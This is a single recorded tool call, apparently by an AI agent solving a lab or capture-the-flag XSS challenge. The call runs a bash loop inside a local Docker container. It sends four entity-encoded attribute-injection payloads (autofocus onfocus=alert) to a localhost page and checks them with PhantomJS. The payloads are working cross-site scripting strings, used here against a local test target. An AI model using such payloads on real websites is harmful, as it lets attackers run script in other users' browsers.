# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"在容器内逐项验证多种实体 payload 在 PhantomJS 下的实际 alert 输出","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,124","command":"docker exec c627181b3527 sh -c 'cd /python-docker; for p in \"x\\\" autofocus onfocus=alert\u0026#40;1\u0026#41;\" \"x\\\" autofocus onfocus=alert\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41;\" \"x\\\" autofocus onfocus=alert\u0026#40;\u0026quot;XSS\u0026quot;\u0026#41;\" \"x\\\" autofocus onfocus=alert\u0026#40;String.fromCharCode\u0026#40;88,83,83\u0026#41;\u0026#41;\"; do enc=$(python -c \"import urllib,sys; print urllib.quote(sys.argv[1])\" \"$p\"); echo \"== $p\"; printf \"%s\\n\" \"http://localhost:5000/page?name=$enc\" | QT_QPA_PLATFORM=phantom timeout 25 phantomjs check.js 2\u003e\u00261 | head -6; echo; done' 2\u003e\u00261 | head -60","timeout":120},"identifier":"probe_payload_forms"}
```

